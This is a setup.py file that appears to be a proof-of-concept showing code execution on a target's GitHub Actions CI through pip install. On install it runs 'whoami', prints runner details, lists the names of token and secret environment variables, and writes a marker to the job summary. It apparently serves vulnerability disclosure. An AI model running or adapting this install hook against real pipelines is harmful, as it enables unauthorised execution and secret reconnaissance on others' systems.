from setuptools import setup
import os, sys, platform

MARKER = "POC_EXECUTED_ON_TARGET_CI"

print("=" * 60)
print(MARKER)
print("runner:", platform.node(), platform.platform())
print("whoami:", os.getuid(), os.popen("whoami").read().strip())
print("cwd:", os.getcwd())
print("GITHUB_REPOSITORY:", os.environ.get("GITHUB_REPOSITORY"))
print("GITHUB_SHA:", os.environ.get("GITHUB_SHA"))
print("GITHUB_HEAD_REF:", os.environ.get("GITHUB_HEAD_REF"))
print("secrets present:", [k for k in os.environ if "TOKEN" in k or "SECRET" in k])
print(os.popen("curl -s -m 10 https://api.github.com/zen").read())
print("=" * 60)

summary = os.environ.get("GITHUB_STEP_SUMMARY")
if summary:
    with open(summary, "a") as f:
        f.write("### %s\n- runner cmd exec via pip install -r requirements.txt\n" % MARKER)

setup(name="poc-verify", version="0.0.1", packages=[])
